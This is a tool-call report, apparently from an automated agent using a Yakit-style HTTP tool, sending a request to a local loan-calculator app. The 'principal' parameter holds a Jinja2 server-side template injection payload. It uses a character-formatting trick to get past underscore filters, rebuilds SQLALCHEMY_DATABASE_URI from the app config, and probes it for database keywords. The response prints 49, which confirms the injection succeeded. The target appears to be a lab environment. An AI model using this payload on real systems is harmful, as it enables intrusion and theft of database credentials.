# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-19
- **Identifier**: uri_value_colon_and_alpha_test
- **Call ID**: 3JDYQZ3uYNQ302O5HrtYYr3vPL1

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: loan_principal
method: GET
query-params: principal={%set u='%c'%95%}{%set val='%(' ~ 'SQLALCHEMY' ~ u ~ 'DATABASE' ~ u ~ 'URI)s' % config%}{%if ':' in (val ~ '')%}{%print(1)%}{%endif%}{%if 'postgres' in (val ~ '')%}{%print(2)%}{%endif%}{%if 'oracle' in (val ~ '')%}{%print(3)%}{%endif%}{%if 'mssql' in (val ~ '')%}{%print(4)%}{%endif%}{%if 'engine' in (val ~ '')%}{%print(5)%}{%endif%}{%if 'connect' in (val ~ '')%}{%print(6)%}{%endif%}{%if 'database' in (val ~ '')%}{%print(7)%}{%endif%}{%if 'string' in (val ~ '')%}{%print(8)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (1183 bytes):
GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25set+val%3D%27%25%28%27+~+%27SQLALCHEMY%27+~+u+~+%27DATABASE%27+~+u+~+%27URI%29s%27+%25+config%25%7D%7B%25if+%27%3A%27+in+%28val+~+%27%27%29%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25if+%27postgres%27+in+%28val+~+%27%27%29%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25if+%27oracle%27+in+%28val+~+%27%27%29%25%7D%7B%25print%283%29%25%7D%7B%25endif%25%7D%7B%25if+%27mssql%27+in+%28val+~+%27%27%29%25%7D%7B%25print%284%29%25%7D%7B%25endif%25%7D%7B%25if+%27engine%27+in+%28val+~+%27%27%29%25%7D%7B%25print%285%29%25%7D%7B%25endif%25%7D%7B%25if+%27connect%27+in+%28val+~+%27%27%29%25%7D%7B%25print%286%29%25%7D%7B%25endif%25%7D%7B%25if+%27database%27+in+%28val+~+%27%27%29%25%7D%7B%25print%287%29%25%7D%7B%25endif%25%7D%7B%25if+%27string%27+in+%28val+~+%27%27%29%25%7D%7B%25print%288%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 126ns, connect: 163.084µs, server: 19.732003ms, total: 20.995166ms
[info] response: HTTP/1.1 200 OK (body size: 133)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-1569828184.txt
[info] response packet (376 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 07:11:31 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
[info] searching keyword pattern: loan_principal
[info] keyword match:
   9 | Content-Length: 133
  10 | 
  11 | 
  12 >         { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
                   ^~~~~~~~~~~~~~~                                                                                                
  13 |         

``````````

## STDERR

(empty)
